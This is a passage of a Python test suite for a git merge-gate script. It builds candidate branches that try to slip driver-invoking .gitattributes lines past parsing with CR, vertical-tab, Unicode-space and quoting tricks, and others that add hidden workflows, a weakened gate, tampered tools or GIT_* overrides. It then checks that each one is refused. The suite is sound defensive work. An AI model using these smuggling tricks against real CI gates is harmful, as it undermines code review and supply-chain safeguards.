    rc, out = integrate(lead, env, "task/nouser")
    assert rc != 0 and f"the gate account {env['MERGE_GATE_USER']} has no passwd entry" in out, out
    assert origin_main() == start


def configure_marker_drivers(tmp, env, lead):
    """Drivers that leave a marker file when run: `mark` in the global config (as git-lfs is in /etc/gitconfig on the
    workstation), `mark2` only in the lead checkout's own .git/config."""
    def marker(kind):
        return f"touch {tmp}/marker.{kind}; cat"
    for scope, name in ((["--global"], "mark"), ([], "mark2")):
        for key, kind in (("filter.{}.clean", "clean"), ("filter.{}.smudge", "smudge"), ("diff.{}.textconv", "textconv"),
                          ("diff.{}.command", "extdiff"), ("merge.{}.driver", "merge")):
            git(lead, env, "config", *scope, key.format(name), marker(f"{name}.{kind}"))
        git(lead, env, "config", *scope, f"filter.{name}.process", f"touch {tmp}/marker.{name}.process; false")
        git(lead, env, "config", *scope, f"filter.{name}.required", "true")


def check_integration_drivers(tmp: Path):
    """No configured filter, textconv, external diff or merge driver runs as the lead on the candidate's content: with
    the attributes naming them already on main (so the refusal of new ones does not apply), the worktree merge (a real
    three-way content merge) and the fast-forward run, and no driver's marker is ever written."""
    attributes = "* filter=mark diff=mark merge=mark\n*.md filter=mark2 diff=mark2 merge=mark2\n"
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {".gitattributes": attributes,
                                                                         "merge.txt": "a\nb\nc\nd\ne\n",
                                                                         "merge.md": "a\nb\nc\nd\ne\n"})

    def origin_main():
        return git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    worker_branch(lead, env, "task/drivers", {"merge.txt": "a\nb\nc\nd\nE\n", "merge.md": "a\nb\nc\nd\nE\n"})
    # main moves on in another clone: the worktree merge is a content merge of both files.
    other = tmp / "other"
    git(tmp, env, "clone", "-q", str(origin), str(other))
    write_files(other, {"merge.txt": "A\nb\nc\nd\ne\n", "merge.md": "A\nb\nc\nd\ne\n"})
    commit_all(other, env, "toy: main moves on")
    git(other, env, "push", "-q", "origin", "main")
    git(lead, env, "fetch", "-q", "origin")
    git(lead, env, "merge", "-q", "--ff-only", "origin/main")
    # The branches of the refusals below, made before any driver is configured (the test's own checkouts would run them).
    refused = []
    for name, files, shown in (
            ("task/attr-filter", {".gitattributes": attributes + "* filter=lfs\n"}, ".gitattributes: * filter=lfs"),
            ("task/attr-nested", {"sub/dir/.gitattributes": "*.x diff=mark\n"}, "sub/dir/.gitattributes: *.x diff=mark"),
            ("task/attr-cr", {"sub/.gitattributes": "a.txt\rfilter=lfs\n"}, "sub/.gitattributes: a.txtfilter=lfs"),
            ("task/attr-ident", {"sub/.gitattributes": "*.c ident export-subst\n"}, "sub/.gitattributes: *.c ident export-subst"),
            ("task/attr-macro", {"sub/.gitattributes": "[attr]mine merge=mark\n"}, "sub/.gitattributes: [attr]mine merge=mark"),
            ("task/attr-lfsconfig", {"deep/.lfsconfig": "[lfs]\nurl = https://lfs.invalid/\n"}, "deep/.lfsconfig: a .lfsconfig"),
            # git reads the attributes right after a quoted pattern's closing quote.
            ("task/attr-quoted", {"q/.gitattributes": '"*"filter=lfs\n'}, 'q/.gitattributes: "*"filter=lfs'),
            ("task/attr-quoted-subst", {"q/.gitattributes": '".forgejo/workflows/*.yml"export-subst\n'},
             'q/.gitattributes: ".forgejo/workflows/*.yml"export-subst'),
            # Not comments for git (its blanks are space, tab, CR, LF): a pattern starting with a vertical tab or a
            # Unicode space, then #.
            ("task/attr-vtab", {"v/.gitattributes": "\v#x filter=lfs\n"}, "v/.gitattributes: #x filter=lfs"),
            ("task/attr-nbsp", {"v/.gitattributes": "\u00a0#x filter=lfs\n"}, "v/.gitattributes: \u00a0#x filter=lfs"),
            # An unset with a value is not one of the plain forms: refused (fail closed).
            ("task/attr-unset-value", {"u/.gitattributes": "* -diff=v\n"}, "u/.gitattributes: * -diff=v")):
        worker_branch(lead, env, name, files)
        refused.append((name, shown))
    worker_branch(lead, env, "task/attr-harmless", {"sub/.gitattributes": "*.sh -whitespace\n* text=auto eol=lf\n"
                                                    "vendor/** linguist-vendored\n*.png -diff binary\n*.y !merge\n"})
    worker_branch(lead, env, "task/attr-removed", {}, remove=(".gitattributes",))
    git(lead, env, "checkout", "-q", "-b", "task/attr-link", "origin/main")
    (lead / "lnk").mkdir(exist_ok=True)
    (lead / "lnk/.gitattributes").symlink_to("../.gitattributes")
    commit_all(lead, env, "feat: a linked .gitattributes")
    git(lead, env, "checkout", "-q", "main")
    configure_marker_drivers(tmp, env, lead)
    # Hooks of the lead's own: none runs on a checkout or a merge of this script; the pre-push hook still guards the push.
    hooks = Path(git(lead, env, "rev-parse", "--path-format=absolute", "--git-path", "hooks"))
    for hook in ("post-checkout", "post-merge", "post-rewrite", "post-commit", "pre-commit", "reference-transaction"):
        (hooks / hook).write_text(f"#!/bin/sh\nps -o args= $PPID >> {tmp}/marker.hook-{hook}\n")
        (hooks / hook).chmod(0o755)
    rc, out = integrate(lead, env, "task/drivers")
    assert rc == 0, out
    # Only the final push runs the lead's hooks (pre-push requires the stamp; reference-transaction fires as it updates
    # the remote-tracking ref): no checkout, merge or fetch of the script does.
    ran = {p.name: p.read_text().split("\n") for p in tmp.glob("marker.*")}
    assert set(ran) <= {"marker.hook-reference-transaction"}, ran
    assert all(line.startswith("git push origin main") for line in ran.get("marker.hook-reference-transaction", []) if line), ran
    for p in tmp.glob("marker.hook-*"):
        p.unlink()
    (hooks / "reference-transaction").unlink()  # the pushes below would fire it again
    assert "pushed main" in out and (hooks / "pre-push").is_file(), out
    for name in ("merge.txt", "merge.md"):  # git's own text merge, not the driver: both sides' lines
        assert git(lead, env, "show", f"origin/main:{name}") == "A\nb\nc\nd\nE", name
    # A candidate may not add such attributes or a .lfsconfig, at any depth, flag or not; harmless ones pass.
    for name, shown in refused:
        for flags in ((), ("--accept-gate-change",)):
            start = origin_main()
            rc, out = integrate(lead, env, name, *flags)
            assert rc != 0 and f"  {shown}" in out and "--accept-gate-change does not waive this" in out, out
            assert origin_main() == start
            drop_worktrees(lead, env)
    # Attributes that select nothing pass the refusal, but every change of a .gitattributes is a gate change: shown
    # line by line and refused without --accept-gate-change; with it, both gates run.
    start = origin_main()
    rc, out = integrate(lead, env, "task/attr-harmless")
    assert rc != 0 and "!!! the candidate changes .gitattributes:\n  +*.sh -whitespace\n" in out, out
    assert "  +*.png -diff binary\n  +*.y !merge\n" in out and ".gitattributes(sub/.gitattributes)" in out, out
    assert "refused: the candidate touches the gate" in out and origin_main() == start, out
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/attr-harmless", "--accept-gate-change")
    assert rc == 0 and "main's gate runs first, then the candidate's" in out and not list(tmp.glob("marker.*")), out
    # Removing one is a gate change too.
    rc, out = integrate(lead, env, "task/attr-removed")
    assert rc != 0 and "  -* filter=mark diff=mark merge=mark\n" in out and ".gitattributes(.gitattributes)" in out, out
    assert "refused: the candidate touches the gate" in out, out
    drop_worktrees(lead, env)
    # A .gitattributes that is not a regular file (a link) is refused too.
    rc, out = integrate(lead, env, "task/attr-link")
    assert rc != 0 and "  lnk/.gitattributes: not a regular file (120000)" in out, out
    assert not list(tmp.glob("marker.*")), [p.name for p in tmp.glob("marker.*")]


HIDDEN_WORKFLOW = """\
name: Hidden
on:
  push:
    branches: [main]
jobs:
  run:
    runs-on: homelab-iac
    steps:
      - run: echo credentialed
"""
EXPORT_TEXT = "$Id$ $Format:%H$"


def check_integration_worktree_config(tmp: Path):
    """Configuration that loads only in the integration worktree (an includeIf on its gitdir) is seen before anything
    is checked out or merged there: its drivers are overridden too (none runs on the checkout of main, the content
    merge or the fast-forward), and a core.hooksPath from it refuses the run."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {
        ".gitattributes": "* filter=mark3 diff=mark3 merge=mark3\n", "merge.txt": "a\nb\nc\nd\ne\n"})
    worker_branch(lead, env, "task/wt-drivers", {"merge.txt": "a\nb\nc\nd\nE\n"})
    worker_branch(lead, env, "task/wt-hooks", {"other.txt": "x\n"})
    other = tmp / "other"
    git(tmp, env, "clone", "-q", str(origin), str(other))
    write_files(other, {"merge.txt": "A\nb\nc\nd\ne\n"})
    commit_all(other, env, "toy: main moves on")
    git(other, env, "push", "-q", "origin", "main")
    git(lead, env, "fetch", "-q", "origin")
    git(lead, env, "merge", "-q", "--ff-only", "origin/main")
    include = tmp / "worktree.inc"
    for key, kind in (("filter.mark3.clean", "clean"), ("filter.mark3.smudge", "smudge"), ("diff.mark3.textconv", "textconv"),
                      ("diff.mark3.command", "extdiff"), ("merge.mark3.driver", "merge")):
        git(lead, env, "config", "--file", str(include), key, f"touch {tmp}/marker.{kind}; cat")
    git(lead, env, "config", "--file", str(include), "filter.mark3.process", f"touch {tmp}/marker.process; false")
    git(lead, env, "config", "--file", str(include), "filter.mark3.required", "true")
    git(lead, env, "config", f"includeIf.gitdir:{lead}/.git/worktrees/.path", str(include))
    # Not seen in the main checkout, only in a worktree.
    assert run(["git", "config", "--get", "filter.mark3.process"], lead, env, check=False).returncode == 1
    rc, out = integrate(lead, env, "task/wt-drivers")
    assert rc == 0 and not list(tmp.glob("marker.*")), (out, [p.name for p in tmp.glob("marker.*")])
    assert git(lead, env, "show", "origin/main:merge.txt") == "A\nb\nc\nd\nE"
    git(lead, env, "config", "--file", str(include), "core.hooksPath", str(tmp / "hooks"))
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    rc, out = integrate(lead, env, "task/wt-hooks")
    assert rc != 0 and f"core.hooksPath is set for the lead in the integration worktree ({tmp / 'hooks'})" in out, out
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    assert not list(tmp.glob("marker.*")), [p.name for p in tmp.glob("marker.*")]


def check_integration_env_overrides(tmp: Path):
    """Every MERGE_GATE_* and LEAD_INTEGRATE_* variable set for a run is named in a NOTE and in the stamp
    (env_override=<name>), never with its value; the pre-push hook still accepts the stamp (the push succeeds)."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    env.update(LEAD_INTEGRATE_REMOTE="origin", MERGE_GATE_UNKNOWN_KNOB="knob-value-17")
    worker_branch(lead, env, "task/env", {"feature-1.txt": "one\n"})
    rc, out = integrate(lead, env, "task/env")
    assert rc == 0 and "pushed main" in out, out
    names = sorted(n for n in env if n.startswith(("MERGE_GATE_", "LEAD_INTEGRATE_"))
                   or n in ("LEAD_WORKTREES_ROOT", "LEAD_WORKTREES_MOUNTINFO", "LEAD_WORKTREES_PIDNS"))
    assert {"MERGE_GATE_PATH", "MERGE_GATE_PUBLIC_IPV4", "MERGE_GATE_IF_INET6", "MERGE_GATE_STRAY_ROOTS",
            "LEAD_WORKTREES_MOUNTINFO", "LEAD_WORKTREES_PIDNS"} <= set(names), names
    assert f"lead-integrate: NOTE environment overrides for this run (names only, recorded in the stamp): {' '.join(names)}\n" in out, out
    stamp = (lead / f".local/merge-gate/{git(lead, env, 'rev-parse', 'main')}.ok").read_text()
    assert [line[len("env_override="):] for line in stamp.splitlines() if line.startswith("env_override=")] == names, stamp
    for name in ("MERGE_GATE_PUBLIC_IPV4", "MERGE_GATE_UNKNOWN_KNOB", "MERGE_GATE_IF_INET6", "MERGE_GATE_STRAY_ROOTS"):
        assert env[name] not in stamp, (name, stamp)
    for value in (env["MERGE_GATE_PUBLIC_IPV4"], "knob-value-17"):
        assert value not in out, (value, out)
        for log in (lead / ".local/merge-gate").glob("integrate.*.log"):
            assert value not in log.read_text(), (value, log)


def check_clean_nested_c1(tmp: Path):
    """clean() removes C1 controls until nothing changes: C2 C2 9B 9B does not rebuild C2 9B."""
    function = next(line for line in INTEGRATE.read_text().splitlines() if line.startswith("clean() "))
    out = subprocess.run(["bash", "-c", function + "; clean"], input=b"a\xc2\xc2\x9b\x9bb\xc2\xc2\xc2\x85\x85\x85c\n",
                         capture_output=True, check=True).stdout
    assert out == b"abc\n", out


def check_integration_unicode_fingerprint(tmp: Path):
    """A finding in a file with a non-ASCII name: the fingerprint to pass to --accept-scan-exception is the decoded value
    of the JSON string the gate prints (the name as it is), and exactly that is accepted; the escaped text as printed
    (é) is not the line the candidate's .gitleaksignore adds and is refused."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    (tmp / "fake-gate.mode").write_text("checks-finding")
    git(lead, env, "checkout", "-q", "-b", "task/fp-unicode", "origin/main")
    write_files(lead, {"café.txt": "a line the fake scanner reports\n"})
    finding_commit = commit_all(lead, env, "feat: a false positive in a non-ASCII name")
    fp = f"{finding_commit}:café.txt:generic-api-key:1"
    (tmp / "finding.fp").write_text(fp)
    write_files(lead, {".gitleaksignore": f"main-ignore-entry\n{fp}\n"})
    commit_all(lead, env, "chore: accept the false positive")
    git(lead, env, "checkout", "-q", "main")
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    escaped = json.dumps(fp)[1:-1]
    assert escaped != fp and "\\u00e9" in escaped
    rc, out = integrate(lead, env, "task/fp-unicode", "--accept-scan-exception", escaped)
    assert rc != 0 and f"the candidate's .gitleaksignore does not add: {escaped}" in out, out
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/fp-unicode", "--accept-scan-exception", fp)
    assert rc == 0 and f"secret-scan exception accepted for this run and recorded in the stamp: {fp}" in out, out
    stamp = (lead / f".local/merge-gate/{git(lead, env, 'rev-parse', 'main')}.ok").read_text()
    assert f"scan_exception={fp}" in stamp.splitlines(), stamp
    assert (tmp / "checks.ignore").read_text() == f"main-ignore-entry\n{fp}\n"


def check_integration_attribute_reads(tmp: Path):
    """lead-integrate.sh reads candidate content as its blobs say, never through git archive: an export-ignored
    workflow the candidate adds is still an added workflow (a gate change), and a workflow under export-subst and ident
    reaches main's parser as the blob has it. The attribute lines are on main first, so the refusal of new ones does
    not apply; added by the candidate itself, the same line is refused."""
    docs = TOY_DOCS.format(marks=tmp / "marks").replace("- name: docs", f"- name: docs {EXPORT_TEXT}")
    attributes = (".forgejo/workflows/hidden.yml export-ignore\n"
                  ".forgejo/workflows/harness-docs-validate.yml export-subst ident\n")
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {
        ".gitattributes": attributes, ".forgejo/workflows/harness-docs-validate.yml": docs})
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    worker_branch(lead, env, "task/hidden", {".forgejo/workflows/hidden.yml": HIDDEN_WORKFLOW})
    worker_branch(lead, env, "task/hidden-own", {".forgejo/workflows/other.yml": HIDDEN_WORKFLOW,
                                                 ".gitattributes": attributes + ".forgejo/workflows/other.yml export-ignore\n"})
    worker_branch(lead, env, "task/plain", {"feature-1.txt": "one\n"})
    rc, out = integrate(lead, env, "task/hidden")
    assert rc != 0 and "the candidate adds workflows or changes their triggers" in out and "hidden.yml(added)" in out, out
    assert "refused: the candidate touches the gate" in out, out
    drop_worktrees(lead, env)
    # Accepted, the workflow reaches main's parser, which refuses a push workflow that is neither gated nor listed.
    rc, out = integrate(lead, env, "task/hidden", "--accept-gate-change")
    assert rc != 0 and "hidden.yml: runs on push but is neither gated nor listed" in out, out
    drop_worktrees(lead, env)
    for flags in ((), ("--accept-gate-change",)):
        rc, out = integrate(lead, env, "task/hidden-own", *flags)
        assert rc != 0 and "  .gitattributes: .forgejo/workflows/other.yml export-ignore" in out, out
        assert "--accept-gate-change does not waive this" in out, out
        drop_worktrees(lead, env)
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    # The step's name as the blob has it: no $Id$ or $Format$ expansion, and so no CHANGED RUN STEP either.
    rc, out = integrate(lead, env, "task/plain")
    assert rc == 0 and f"harness-docs-validate.yml: docs {EXPORT_TEXT}\n" in out, out
    assert "CHANGED RUN STEP" not in out, out


def check_integration_binary_tripwires(tmp: Path):
    """The gitleaks:allow and MERGE_GATE_NO_LOOPBACK tripwires read every file as text: under -diff or binary (on main
    first, so the attribute rule does not apply) and on an added line that starts with "++" (shown as "+++" inside the
    hunk), each is still a gate change, refused without --accept-gate-change."""
    attributes = "hidden.txt -diff\nbinary.txt binary\nloop.txt -diff\n"
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {".gitattributes": attributes})
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    for name, files, shown in (
            ("task/allow-nodiff", {"hidden.txt": "token = abc  # gitleaks:allow\n"}, "gitleaks:allow in: hidden.txt"),
            ("task/allow-binary", {"binary.txt": "token = abc  # gitleaks:allow\n"}, "gitleaks:allow in: binary.txt"),
            ("task/loop-nodiff", {"loop.txt": "MERGE_GATE_NO_LOOPBACK=1\n"}, "MERGE_GATE_NO_LOOPBACK in: loop.txt"),
            ("task/allow-plusplus", {"plus.txt": "one\n++ token = abc  # gitleaks:allow\n"}, "gitleaks:allow in: plus.txt")):
        worker_branch(lead, env, name, files)
        rc, out = integrate(lead, env, name)
        assert rc != 0 and f"!!! the candidate adds {shown}" in out, (name, out)
        assert "refused: the candidate touches the gate" in out, (name, out)
        drop_worktrees(lead, env)
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start


def check_integration_tripwires_diff_config(tmp: Path):
    """The tripwires parse a diff of their own shape whatever the lead's config says: with color.ui=always,
    diff.renames=copies, diff.noprefix and diff.mnemonicPrefix in the global config, each case is still a gate change,
    and so is a line copied with its whole file (copy detection would show no added line)."""
    attributes = "hidden.txt -diff\nbinary.txt binary\nloop.txt -diff\n"
    allowed = "token = abc  # gitleaks:allow\nmore\n"
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {".gitattributes": attributes, "allowed.txt": allowed})
    for key, value in (("color.ui", "always"), ("color.diff", "always"), ("diff.renames", "copies"),
                       ("diff.noprefix", "true"), ("diff.mnemonicPrefix", "true")):
        git(lead, env, "config", "--global", key, value)
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    for name, files, shown in (
            ("task/allow-nodiff", {"hidden.txt": "token = abc  # gitleaks:allow\n"}, "gitleaks:allow in: hidden.txt"),
            ("task/allow-binary", {"binary.txt": "token = abc  # gitleaks:allow\n"}, "gitleaks:allow in: binary.txt"),
            ("task/loop-nodiff", {"loop.txt": "MERGE_GATE_NO_LOOPBACK=1\n"}, "MERGE_GATE_NO_LOOPBACK in: loop.txt"),
            ("task/allow-plusplus", {"plus.txt": "one\n++ token = abc  # gitleaks:allow\n"}, "gitleaks:allow in: plus.txt"),
            ("task/allow-copied", {"copy.txt": allowed, "allowed.txt": allowed + "changed\n"}, "gitleaks:allow in: copy.txt")):
        worker_branch(lead, env, name, files)
        rc, out = integrate(lead, env, name)
        assert rc != 0 and f"!!! the candidate adds {shown}" in out, (name, out)
        assert "refused: the candidate touches the gate" in out, (name, out)
        drop_worktrees(lead, env)
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    # The copy is what copy detection sees, under this config (the test's premise).
    assert "copy from allowed.txt" in git(lead, env, "diff", "--no-color", "origin/main", "task/allow-copied")


def check_integration_git_env(tmp: Path):
    """A GIT_* variable outside the allow-list refuses the run, named, never with its value; GIT_LITERAL_PATHSPECS
    (which would keep the pathspec magic from being parsed) is one of them. An allowed one runs, and the caller's
    editor and pager are never used (both false here: either would fail the run)."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    worker_branch(lead, env, "task/attrs", {"sub/.gitattributes": "*.sh -whitespace\n"})
    worker_branch(lead, env, "task/plain", {"feature-1.txt": "one\n"})
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    for name, value in (("GIT_LITERAL_PATHSPECS", "1"), ("GIT_INDEX_FILE", str(tmp / "secret-index-path"))):
        rc, out = integrate(lead, dict(env, **{name: value}), "task/attrs")
        assert rc != 0 and f"refusing to run with git's environment set: {name} (unset it;" in out, out
        assert str(tmp / "secret-index-path") not in out, out
        assert "worktree" not in out, "refused before any git call"
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    rc, out = integrate(lead, dict(env, GIT_EDITOR="false", GIT_PAGER="false", GIT_TERMINAL_PROMPT="0"), "task/plain")
    assert rc == 0 and "pushed main" in out, out
    # Without the variable, the .gitattributes change is a gate change, found without any pathspec.
    rc, out = integrate(lead, env, "task/attrs")
    assert rc != 0 and ".gitattributes(sub/.gitattributes)" in out and "touches the gate" in out, out


def check_integration_regular_reads(tmp: Path):
    """The single files read by path (the Makefile's install-hooks target, harness.yaml, the parser, the gate files)
    must be regular blobs: a link (whose target string git would show as its text) is refused, flag or not."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | {"Makefile": "install-hooks:\n\t@true\n"})
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    for name, path in (("task/link-makefile", "Makefile"), ("task/link-harness", "harness.yaml"),
                       ("task/link-parser", "scripts/merge-gate-steps.py")):
        git(lead, env, "checkout", "-q", "-b", name, "origin/main")
        target = lead / path
        target.unlink(missing_ok=True)
        target.symlink_to("shared.txt" if "/" not in path else "../shared.txt")
        commit_all(lead, env, f"feat: {path} as a link")
        git(lead, env, "checkout", "-q", "main")
        for flags in ((), ("--accept-gate-change",)):
            rc, out = integrate(lead, env, name, *flags)
            if path.startswith("scripts/") and not flags:  # a gate file: the gate change stops it first
                assert rc != 0 and "refused: the candidate touches the gate" in out, (name, out)
            else:  # the gate file when the candidate's gate is copied, after main's gate passed
                assert rc != 0 and f"refused: {path} in the candidate is not a regular file (mode 120000)" in out, (name, out)
            assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
            drop_worktrees(lead, env)


def check_integration_public_ipv4_errors(tmp: Path):
    """The site's public IPv4 is not printed on the error paths either: a malformed MERGE_GATE_PUBLIC_IPV4 is named, not
    quoted, and a steps-unit property main's parser writes that the lead refuses is named by its key only."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    worker_branch(lead, env, "task/plain", {"feature-1.txt": "one\n"})
    start = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    malformed = "198.51.100.777"
    rc, out = integrate(lead, dict(env, MERGE_GATE_PUBLIC_IPV4=malformed), "task/plain")
    assert rc != 0 and "MERGE_GATE_PUBLIC_IPV4 is not an IPv4 address" in out and malformed not in out, out
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    drop_worktrees(lead, env)
    # A main parser whose IPAddressDeny line the lead refuses (a character outside the allowed set at its end).
    marker = "f\"IPAddressDeny={' '.join(deny)}\","
    parser = STEPS.read_text().replace(marker, marker[:-2] + ";\",")
    assert parser != STEPS.read_text()
    other = tmp / "other"
    git(tmp, env, "clone", "-q", str(origin), str(other))
    write_files(other, {"scripts/merge-gate-steps.py": parser})
    commit_all(other, env, "toy: main's parser writes a property the lead refuses")
    git(other, env, "push", "-q", "origin", "main")
    rc, out = integrate(lead, env, "task/plain")
    assert rc != 0 and "unexpected steps-unit property from the parser: IPAddressDeny (only the leading letters" in out, out
    assert env["MERGE_GATE_PUBLIC_IPV4"] not in out and "2001:db8::99" not in out, out


def check_gate_attribute_reads(tmp: Path):
    """merge-gate.sh's own plan reads the workflows as their blobs say, not from the checkout (ident) or through git
    archive (export-subst): the step runs the blob's text, and main's copy compares equal to the candidate's."""
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-gate"
    body = f"printf '%s\\n' '{EXPORT_TEXT}' >> \"$MARKS/export\""
    write_files(repo, toy_gate_files(marks, body=body) | {".gitattributes": ".forgejo/workflows/*.yml export-subst ident\n"})
    git(repo, env, "init", "-q")
    base = commit_all(repo, env, "toy: base")
    write_files(repo, {"unrelated.txt": "one\n"})
    commit_all(repo, env, "toy: candidate")
    result = run(["bash", str(GATE), ".", "main"], repo, dict(env, MERGE_GATE_BASE=base), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and "CHANGED RUN STEP" not in out, out
    assert (marks / "export").read_text() == EXPORT_TEXT + "\n", (marks / "export").read_text()


def check_weakened_gate(tmp: Path):
    """The real gate on main fails a candidate whose own gate was weakened to pass at once."""
    marks = tmp / "marks"
    marks.mkdir()
    env, origin, lead = setup_integration(tmp, toy_gate_files(marks))
    # The real gate runs with PATH=/usr/bin:/bin; its plan needs an interpreter with PyYAML.
    env["MERGE_GATE_PYTHON"] = sys.executable
    start = git(lead, env, "rev-parse", "main")
    worker_branch(lead, env, "task/weaken", {
        "scripts/merge-gate.sh": WEAK_GATE,
        ".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="exit 3"),
    })
    rc, out = integrate(lead, env, "task/weaken")
    assert rc != 0 and "refused: the candidate touches the gate" in out, out
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/weaken", "--accept-gate-change")
    assert rc != 0, out
    assert "THE GATE ITSELF CHANGED in this candidate: scripts/merge-gate.sh" in out, out
    assert "the main merge gate failed" in out, out
    assert "merge-gate-steps: !!! CHANGED RUN STEP (same name, other body): validate.yml: third" in out, out
    assert "merge-gate: FAIL step 5/8 validate.yml: third (exit 3" in out, out
    assert "weakened-gate-ran" not in (tmp / "gate.calls").read_text(), "the weakened gate never got to vote"
    assert git(lead, env, "rev-parse", "main") == start
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    assert not list((lead / ".local/merge-gate").glob("*.ok"))


def check_tool_verification(tmp: Path):
    """The real gate through lead-integrate.sh with a tool directory to verify: good passes, tampering fails."""
    marks = tmp / "marks"
    marks.mkdir()
    tools = tmp / "tools"
    table, payload = make_tool_tree(tools)
    # main's parser with this tool table and owner (the real one requires root-owned files of the CI pins).
    parser = STEPS.read_text().replace('\nif __name__ == "__main__":',
                                       f"\nTOOLS = {table!r}\nTOOL_OWNER_UID = {os.getuid()}\n\nif __name__ == \"__main__\":")
    body = 'echo "third cli=${TF_CLI_CONFIG_FILE:-unset}" >> "$MARKS/order"'
    env, origin, lead = setup_integration(tmp, toy_gate_files(marks, body=body) | {"scripts/merge-gate-steps.py": parser})
    # The lead's own CLI configuration never reaches the steps: the gate sets the mirror's (TASK-119).
    env.update(MERGE_GATE_PYTHON=sys.executable, MERGE_GATE_TOOLS=str(tools), TF_CLI_CONFIG_FILE=str(tmp / "lead.tfrc"))
    worker_branch(lead, env, "task/tools", {"feature-1.txt": "one\n", "docs/knowledge-map.md": "feature-0.txt\nfeature-1.txt\n"})
    rc, out = integrate(lead, env, "task/tools")
    assert rc == 0 and " tools=verified " in out, out
    assert f"merge-gate: providers: the mirror in {tools}/providers only" in out, out
    assert f"third cli={tools}/{M.PROVIDERS_CONFIG}" in (marks / "order").read_text().splitlines(), (marks / "order").read_text()
    sha = git(lead, env, "rev-parse", "main")
    # A lock file naming a provider version the mirror lacks (a Renovate bump before the role is applied): refused
    # before any step, naming the role's command; served from the mirror, it passes.
    archive_bytes = b"PK-the-registry-zip"
    digest = hashlib.sha256(archive_bytes).hexdigest()
    lock = {"stacks/x/.terraform.lock.hcl": lock_text("registry.opentofu.org/bpg/proxmox", "0.113.0", [digest])}
    (marks / "order").write_text("")
    worker_branch(lead, env, "task/tools-bump", lock | {"feature-bump.txt": "x\n"})
    rc, out = integrate(lead, env, "task/tools-bump")
    assert rc != 0 and "registry.opentofu.org/bpg/proxmox 0.113.0 (stacks/x/.terraform.lock.hcl) is not in the gate's provider mirror" in out, out
    assert "make agent-compute-configure" in out and "mirror does not serve; nothing was run" in out, out
    assert (marks / "order").read_text() == "" and git(lead, env, "rev-parse", "main") == sha
    drop_worktrees(lead, env)
    drop_runs(tmp)
    where = tools / M.PROVIDERS_DIR / "registry.opentofu.org/bpg/proxmox"
    where.mkdir(parents=True)
    (where / M.provider_zip("proxmox", "0.113.0")).write_bytes(archive_bytes)
    for path in [tools / M.PROVIDERS_DIR, *(tools / M.PROVIDERS_DIR).rglob("*")]:
        path.chmod(0o755 if path.is_dir() else 0o644)
    rc, out = integrate(lead, env, "task/tools-bump")
    assert rc == 0 and f"provider from the mirror: registry.opentofu.org/bpg/proxmox 0.113.0 sha256:{digest}" in out, out
    sha = git(lead, env, "rev-parse", "main")
    drop_worktrees(lead, env)
    drop_runs(tmp)
    assert "tools=unverified" not in (lead / f".local/merge-gate/{sha}.ok").read_text()
    for label, spoil, restore in (
            ("tampered", lambda: (tools / "bin/zipped").write_bytes(b"tampered"),
             lambda: (tools / "bin/zipped").write_bytes(payload["zipped"])),
            ("group-writable", lambda: (tools / "bin/raw").chmod(0o664), lambda: (tools / "bin/raw").chmod(0o644))):
        spoil()
        worker_branch(lead, env, f"task/tools-{label}", {f"feature-{label}.txt": "x\n"})
        rc, out = integrate(lead, env, f"task/tools-{label}")
        assert rc != 0 and "do not match the CI pins; nothing was run" in out and "the trusted checks failed" in out, (label, out)
        assert git(lead, env, "rev-parse", "main") == sha, label
        restore()
        drop_worktrees(lead, env)
        drop_runs(tmp)


# ── 4b. steps units on a validation guest (TASK-118, work package 312) ───────────────────────────────────────────
REMOTE = ROOT / "scripts/merge-gate-remote.sh"
# Stub ssh: the validation guest is a scratch root on this machine ($FAKE_GUEST). It records each call, refuses unless
# the lead's options are all there, plays the guest's host key and reachability as the test says, can corrupt the
# transfer or drop the unit's session, and then runs the command as the guest's login shell would (sh -c), in the
# guest's home, with the guest's own environment only (nothing of the lead's).
FAKE_SSH = r"""#!/usr/bin/env bash
G=$FAKE_GUEST
opts=()
while [ $# -gt 0 ] && [ "$1" != -- ]; do opts+=("$1"); shift; done
[ "${1:-}" = -- ] && [ $# -eq 3 ] || { echo "ssh stub: expected options, --, a destination and one command" >&2; exit 254; }
dest=$2 cmd=$3
printf '%s\n' "${opts[@]}" > "$G/ssh.argv"
# Every session of the lead's starts from an empty environment (env -i, the host's session_path, LC_ALL=C).
case "$cmd" in "exec /usr/bin/env -i 'PATH="*"' LC_ALL=C "*) ;; *) echo "ssh stub: the command does not start with env -i" >&2; exit 254 ;; esac
